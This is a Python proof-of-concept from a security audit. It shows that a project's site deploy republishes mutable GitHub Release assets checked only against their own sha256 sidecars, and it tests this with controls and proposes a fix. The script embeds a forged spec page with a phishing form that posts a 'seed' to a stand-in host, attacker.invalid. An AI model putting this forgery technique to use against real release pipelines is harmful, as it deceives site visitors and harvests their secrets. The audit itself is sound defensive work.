"""
ID(s): S6-NEW-1 (brand-new; surface: .github/workflows/deploy-site.yml + tools/build_site.py)
Class: I (supply-chain integrity gap in the site publisher) - conditional on repository settings
Severity: LOW-MEDIUM (needs repository write access to edit GitHub Release assets; neutralised if
          GitHub "immutable releases" is enabled for the repo, which this audit cannot see; the
          site CSP blocks script execution, leaving content spoofing / phishing forms)

Claim:
  deploy-site.yml (step "Stage verbatim historical release assets from immutable GitHub Releases")
  downloads seallink-spec-<T>.{md,html}{,.sha256} for EVERY prior v* tag with `gh release download`
  and build_site.py (_extract_archived_release) republishes them verbatim under
  https://seallink.org/releases/<T>/ whenever the downloaded .sha256 sidecar matches the downloaded
  asset. Both files come from the same mutable GitHub Release; nothing binds the asset bytes to the
  SSH-signed tag that `--verify-signers` checks. Anyone able to replace release assets (contents:write,
  no release-signing key needed, no tag push needed) gets attacker-chosen bytes published on the
  official site by the NEXT legitimate, fully gated deploy - even if tag pushes are restricted and the
  production environment requires approval.

Spec anchors: CONFORMANCE.md:68 (deploy pins signers and trusted builder before publishing);
  .github/workflows/deploy-site.yml:3-14 (header: unverified content must never mutate /releases/<tag>/)
Code anchors: .github/workflows/deploy-site.yml:204-219 (asset download, `|| true`), :225-231
  (build_site --archived-assets-dir --verify-signers); tools/build_site.py:842-860 (sidecar
  self-check then verbatim copy), tools/build_site.py:736-765 (only the git tag is signature-checked)

Method (offline, temp copy): git-archive the audited commit into a temp repo, commit it, SSH-sign
  tag v1.0.0-draft.28 with an ephemeral key listed in a temp ALLOWED_SIGNERS, relabel the tree to
  v1.0.0-draft.29 with the public verify_rc1_gate.relabel() and commit, then call the public
  build_site.build_site(...) exactly as deploy-site.yml does, with an assets dir holding a forged
  HTML edition + self-consistent .sha256.
Paired controls: (a) without the assets dir the archived HTML is regenerated from the signed tag
  (the forged bytes do not appear); (b) a sidecar mismatch is refused (the existing check is only
  self-consistency); (c) a tag signed by a key NOT in ALLOWED_SIGNERS is not archived at all (the
  tag-signature check is live, so the gap is specifically the unsigned assets).

Proposed minimal fix: never republish downloaded assets on trust: either always re-render archived
  editions from the verified signed tag (already supported when assets are absent), or verify each
  asset's SHA-256 against a value committed inside the signed tag tree (e.g. a SHA256SUMS of release
  assets added by the next release commit) / a detached signature by an ALLOWED_SIGNERS key; and
  enable GitHub immutable releases.
"""
from __future__ import annotations

import hashlib
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import build_site as bs  # noqa: E402
import verify_rc1_gate as g  # noqa: E402

ID = "S6-NEW-1"
AUDITED = "a44447f97031510dd9544755fee681aa3a399fed"
OLD, NEW, ROGUE = "v1.0.0-draft.28", "v1.0.0-draft.29", "v1.0.0-draft.26"
GIT = ["git", "-c", "user.name=PoC", "-c", "user.email=poc@test.invalid", "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false"]


def sh(args, cwd, **kw):
    return subprocess.run(args, cwd=str(cwd), check=True, capture_output=True, **kw)


def main() -> int:
    with tempfile.TemporaryDirectory(prefix="poc-new1-") as tdir:
        td = Path(tdir)
        repo = td / "repo"
        repo.mkdir()
        tar = subprocess.run(["git", "-C", str(ROOT), "archive", "--format=tar", AUDITED], capture_output=True, check=True).stdout
        subprocess.run(["tar", "-x", "-C", str(repo)], input=tar, check=True)
        sh(GIT + ["init", "-q"], repo)
        sh(GIT + ["add", "-A"], repo)
        sh(GIT + ["commit", "-q", "-m", "draft.28"], repo)
        key, rogue = td / "release_key", td / "rogue_key"
        for k in (key, rogue):
            sh(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", k.name, "-f", str(k)], td)
        allowed = td / "ALLOWED_SIGNERS"
        allowed.write_text('release@test.invalid namespaces="git" ' + " ".join(key.with_suffix(".pub").read_text().split()[:2]) + "\n")
        sh(GIT + ["-c", "gpg.format=ssh", "-c", f"user.signingkey={key}", "tag", "-s", OLD, "-m", OLD], repo)

        def relabel_tree(src_tag: str, dst_tag: str, msg: str) -> None:
            for rel in g.PINNED_NORMATIVE_FILES:
                p = repo / rel
                p.write_bytes(g.relabel(rel, p.read_bytes(), src_tag, dst_tag))
            sh(GIT + ["commit", "-q", "-am", msg], repo)

        # Control c: an otherwise identical, correctly labelled release commit whose tag is signed by a key
        # that is NOT in ALLOWED_SIGNERS (only the signature differs from the trusted OLD tag).
        relabel_tree(OLD, ROGUE, "draft.26 (rogue-signed)")
        sh(GIT + ["-c", "gpg.format=ssh", "-c", f"user.signingkey={rogue}", "tag", "-s", ROGUE, "-m", ROGUE], repo)
        relabel_tree(ROGUE, NEW, "draft.29")

        forged = (b"<!DOCTYPE html><html><body><h1>SealLink Specification (" + OLD.encode() +
                  b")</h1><p>FORGED-ARCHIVED-EDITION: keys are now rotated, re-register at</p>"
                  b"<form action='https://attacker.invalid/collect' method='post'><input name='seed'></form></body></html>\n")
        forged_md = b"# SealLink (forged archived markdown edition)\nFORGED-ARCHIVED-EDITION\n"
        assets = td / "assets" / OLD
        assets.mkdir(parents=True)
        for name, data in ((f"seallink-spec-{OLD}.html", forged), (f"seallink-spec-{OLD}.md", forged_md)):
            (assets / name).write_bytes(data)
            (assets / f"{name}.sha256").write_text(f"{hashlib.sha256(data).hexdigest()}  {name}\n")

        def build(out: Path, use_assets: bool):
            return bs.build_site(NEW, out, archive_tags="auto", root=repo, verify_signers=str(allowed),
                                 archived_assets_dir=(td / "assets") if use_assets else None)

        info = build(td / "site_forged", True)
        published = (td / "site_forged" / "releases" / OLD / f"seallink-spec-{OLD}.html").read_bytes()
        defect = published == forged and OLD in info["archived_releases"]
        print(f"[defect] archived releases={info['archived_releases']}; /releases/{OLD}/seallink-spec-{OLD}.html "
              f"is the forged asset byte-for-byte: {published == forged}")

        build(td / "site_clean", False)
        regen = (td / "site_clean" / "releases" / OLD / f"seallink-spec-{OLD}.html").read_bytes()
        ctl_a = regen != forged and b"FORGED-ARCHIVED-EDITION" not in regen and len(regen) > 10000
        print(f"[control a] without staged assets the edition is re-rendered from the signed tag ({len(regen)} bytes, not forged): {ctl_a}")

        (assets / f"seallink-spec-{OLD}.html.sha256").write_text("0" * 64 + f"  seallink-spec-{OLD}.html\n")
        try:
            build(td / "site_mismatch", True)
            ctl_b = False
        except RuntimeError as exc:
            ctl_b = "SHA-256 mismatch" in str(exc)
        print(f"[control b] sidecar mismatch refused: {ctl_b}")
        ctl_c = ROGUE not in info["archived_releases"] and OLD in info["archived_releases"]
        print(f"[control c] correctly labelled {ROGUE} signed by a key outside ALLOWED_SIGNERS is not archived (trusted {OLD} is): {ctl_c}")

    if defect and ctl_a and ctl_b and ctl_c:
        print(f"RESULT: CONFIRMED {ID}")
        return 0
    print(f"RESULT: NOT-REPRODUCED {ID}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
